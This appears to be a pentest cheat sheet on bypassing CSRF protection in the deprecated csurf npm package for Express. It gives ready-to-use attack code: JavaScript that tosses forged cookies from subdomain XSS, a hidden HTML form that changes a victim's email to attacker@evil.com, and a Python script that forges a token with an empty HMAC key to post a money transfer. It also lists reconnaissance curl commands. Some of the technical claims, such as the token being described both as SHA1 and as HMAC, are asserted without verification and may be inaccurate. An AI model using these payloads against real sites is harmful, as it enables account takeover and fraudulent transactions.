# csurf NPM Package CSRF Bypass Techniques

**Package:** `csurf` (npm) — Node.js/Express CSRF middleware (deprecated)

Two bypass techniques:
1. **Cookie tossing via subdomain XSS** — read `_csrf` secret, forge matching token, deliver via GET query parameter
2. **Forged token via broken HMAC** — compute valid token using empty secret, no subdomain XSS required

## How csurf Works

```javascript
app.use(csrf({ cookie: true }));
axios.defaults.xsrfCookieName = 'XSRF-TOKEN';
```

- `_csrf` cookie: secret (clear text, no signature)
- `XSRF-TOKEN` cookie: CSRF token (SHA1 of secret)
- `X-Xsrf-Token` header: must match `XSRF-TOKEN`

Token format: `salt-hmac_value` (or `salt.hmac_value`).

---

## Variant 1: Cookie Tossing via Subdomain XSS

**Design flaws exploited:**
1. Secret in `_csrf` cookie in clear text — no signature/encryption
2. No cookie signature checking — attacker can set arbitrary `_csrf` values
3. `XSRF-TOKEN` cookie not validated — removing it → 200 OK
4. Token accepted from GET/POST params — `req.body._csrf`, `req.query._csrf`, multiple headers

### Step 1: Calculate valid token

```javascript
const salt = 'attacker';
const secret = 'attacker';
// token = salt + '-' + sha1(salt + '-' + secret)
// Result: "attacker-pBdvpVWmRdpgaTY_hv7yvjLW3GU"
```

### Step 2: Cookie toss via subdomain XSS

```javascript
// Execute from XSS on subdomain.victim.co.uk
document.cookie = "_csrf=attacker; domain=victim.co.uk; path=/target-path";
document.cookie = "XSRF-TOKEN=attacker-pBdvpVWmRdpgaTY_hv7yvjLW3GU; domain=victim.co.uk; path=/target-path";
```

### Step 3: Submit via GET parameter

```html
<form action="https://victim.co.uk/target-path?_csrf=attacker-pBdvpVWmRdpgaTY_hv7yvjLW3GU" method="POST">
    <input type="hidden" name="email" value="attacker@evil.com" />
    <input type="submit" />
</form>
```

Browser sends tossed `_csrf` cookie (attacker's secret); GET parameter fallback (`req.query._csrf`) validates against it.

---

## Variant 2: Forged Token via Broken HMAC (No XSS Required)

Flawed validation splits on separator and verifies only part of token — attacker computes HMAC over predictable value with empty key.

```python
import hmac, hashlib, base64
import requests

salt = "aaaa"
forged_value = hmac.new(b"", salt.encode(), hashlib.sha1).hexdigest()
forged_token = f"{salt}.{forged_value}"

requests.post("https://target.com/transfer",
    headers={"X-XSRF-Token": forged_token},
    cookies={"XSRF-TOKEN": forged_token},
    data={"amount": "1000", "to": "attacker"})
```

---

## Reconnaissance

```bash
# Check for csurf cookies
curl -sI https://target.com/login | grep -i "set-cookie"

# Check GET param acceptance
curl -X POST "https://target.com/action?_csrf=test" -b "_csrf=test"

# Detect in package.json
cat package.json | grep csurf
```

**Test sequence:**
1. Capture CSRF-protected request
2. Modify token to invalid — does it reject?
3. Remove token entirely — does it reject?
4. Send forged token (matching cookie to header with arbitrary values)

## Notes

- Variant 1 requires subdomain XSS or cookie injection vector
- Variant 2 requires no XSS — broken HMAC alone enables forgery
- Affects `csurf <= 1.11.0` with `{ cookie: true }` configuration
- Replacements: `csrf-csrf` and `helmet` with proper CSRF config
